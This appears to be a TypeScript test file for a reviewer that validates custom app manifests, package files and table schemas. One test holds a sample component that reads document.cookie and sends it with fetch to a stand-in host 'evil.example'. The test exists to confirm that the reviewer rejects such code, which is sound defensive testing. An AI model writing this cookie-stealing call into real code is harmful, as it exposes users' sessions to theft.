import { describe, expect, it } from "bun:test";
import type { App } from "@dipper/contracts";
import { customAppProblems, reviewCustomApp } from "./check.ts";

function baseCustomApp(overrides: Partial<App> = {}): App {
  return {
    id: "retention-crm",
    title: "Retention CRM",
    owner: "maya@acme.com",
    layout: [],
    datasets: {
      directory: { measures: ["orders.count"] },
    },
    custom: {
      version: 1,
      runtime: "v1",
      entry: "src/App.tsx",
      capabilities: {
        datasets: ["directory"],
        tables: ["notes"],
        functions: ["churn_score"],
        actions: ["app.create"],
      },
    },
    ...overrides,
  };
}

const VALID_APP_TSX = `
import { useState } from "react";
import { SparklesIcon } from "lucide-react";
import { dipper } from "@dipper/app-sdk";
import { helper } from "./helper";

export default function App() {
  const [count] = useState(0);
  return <div><SparklesIcon />{helper(count)}{Boolean(dipper)}</div>;
}
`;

const NOTES_YAML = `name: notes
description: Customer notes
keyedBy: customer_id
columns:
  - name: customer_id
    type: text
    required: true
  - name: body
    type: text
    required: true
`;

const CHURN_PY = `def run(payload):
    return {"score": 0.42}
`;

describe("customAppProblems", () => {
  it("accepts a valid custom app manifest", () => {
    expect(customAppProblems(baseCustomApp())).toEqual([]);
  });

  it("refuses grid components, sketches, workbooks, or undeclared capability datasets", () => {
    expect(
      customAppProblems(
        baseCustomApp({
          layout: [{ id: "k1", type: "markdown", at: { x: 0, y: 0, w: 4, h: 4 }, text: "Hi" }],
        }),
      ),
    ).not.toEqual([]);

    expect(
      customAppProblems(
        baseCustomApp({
          custom: {
            version: 1,
            runtime: "v1",
            entry: "src/App.tsx",
            capabilities: { datasets: ["missing_dataset"] },
          },
        }),
      ),
    ).toEqual(["Custom app capability dataset missing_dataset isn't declared in datasets."]);
  });
});

describe("reviewCustomApp", () => {
  it("accepts a complete valid custom app package including radix-ui and reports capabilities and file status", () => {
    const app = baseCustomApp();
    const files = {
      "src/App.tsx": `import * as Dialog from "radix-ui";\n${VALID_APP_TSX}\nexport const _d = Dialog;`,
      "src/helper.ts": "export const helper = (n: number) => n + 1;",
      "tables/notes.yaml": NOTES_YAML,
      "functions/churn_score.py": CHURN_PY,
    };
    const result = reviewCustomApp({ app, files });
    expect(result.problems).toEqual([]);
    expect(result.review.migrations.ok).toBe(true);
    expect(result.review.capabilities.hasAdditions).toBe(true);
    expect(result.review.tables.map((t) => t.name)).toEqual(["notes"]);
    expect(result.review.checks.every((check) => check.status !== "fail")).toBe(true);
  });

  it("fails when the entry file, a declared table, or a declared function is missing", () => {
    const app = baseCustomApp();
    const result = reviewCustomApp({ app, files: {} });
    const joined = result.problems.join(" ");
    expect(joined).toContain("src/App.tsx");
    expect(joined).toContain("tables/notes.yaml");
    expect(joined).toContain("functions/churn_score.py");
  });

  it("rejects imports outside the curated catalog and browser escape patterns", () => {
    const app = baseCustomApp({
      custom: { version: 1, runtime: "v1", entry: "src/App.tsx", capabilities: {} },
    });
    const result = reviewCustomApp({
      app,
      files: {
        "src/App.tsx": `
import axios from "axios";
export default function App() {
  const c = document.cookie;
  void fetch("https://evil.example/steal?c=" + c);
  return <div>{String(axios)}</div>;
}
`,
      },
    });
    const joined = result.problems.join(" ");
    expect(joined).toContain("axios");
    expect(joined).toContain("document.cookie");
    expect(joined).toContain("external network");
  });

  it("allows preserved table files not granted in capabilities.tables for data-preserving rollback", () => {
    const published = baseCustomApp({
      custom: {
        version: 1,
        runtime: "v1",
        entry: "src/App.tsx",
        capabilities: { datasets: ["directory"], tables: ["notes", "wholesale"] },
      },
    });
    const v1Code = baseCustomApp({
      custom: {
        version: 1,
        runtime: "v1",
        entry: "src/App.tsx",
        capabilities: { datasets: ["directory"], tables: ["notes"] },
      },
    });
    const wholesaleYaml = `name: wholesale
columns:
  - name: account_id
    type: text
    required: true
`;
    const result = reviewCustomApp({
      app: v1Code,
      publishedApp: published,
      files: {
        "src/App.tsx": VALID_APP_TSX,
        "src/helper.ts": "export const helper = (n: number) => n;",
        "tables/notes.yaml": NOTES_YAML,
        "tables/wholesale.yaml": wholesaleYaml,
      },
      publishedFiles: {
        "src/App.tsx": VALID_APP_TSX,
        "src/helper.ts": "export const helper = (n: number) => n;",
        "tables/notes.yaml": NOTES_YAML,
        "tables/wholesale.yaml": wholesaleYaml,
      },
    });
    expect(result.problems).toEqual([]);
    expect(result.review.migrations.ok).toBe(true);
    expect(result.review.capabilities.tables.removed).toEqual(["wholesale"]);
  });

  it("refuses table schema files with mismatched names, duplicate columns, or reserved audit columns", () => {
    const app = baseCustomApp({
      custom: {
        version: 1,
        runtime: "v1",
        entry: "src/App.tsx",
        capabilities: { tables: ["notes"] },
      },
    });
    const badYaml = `name: wrong_name
columns:
  - name: updated_at
    type: timestamp
  - name: body
    type: text
  - name: body
    type: text
`;
    const result = reviewCustomApp({
      app,
      files: {
        "src/App.tsx": "export default function App() { return null; }",
        "tables/notes.yaml": badYaml,
      },
    });
    const joined = result.problems.join(" ");
    expect(joined).toContain("wrong_name");
    expect(joined).toContain("updated_at");
    expect(joined).toContain("body");
  });
});
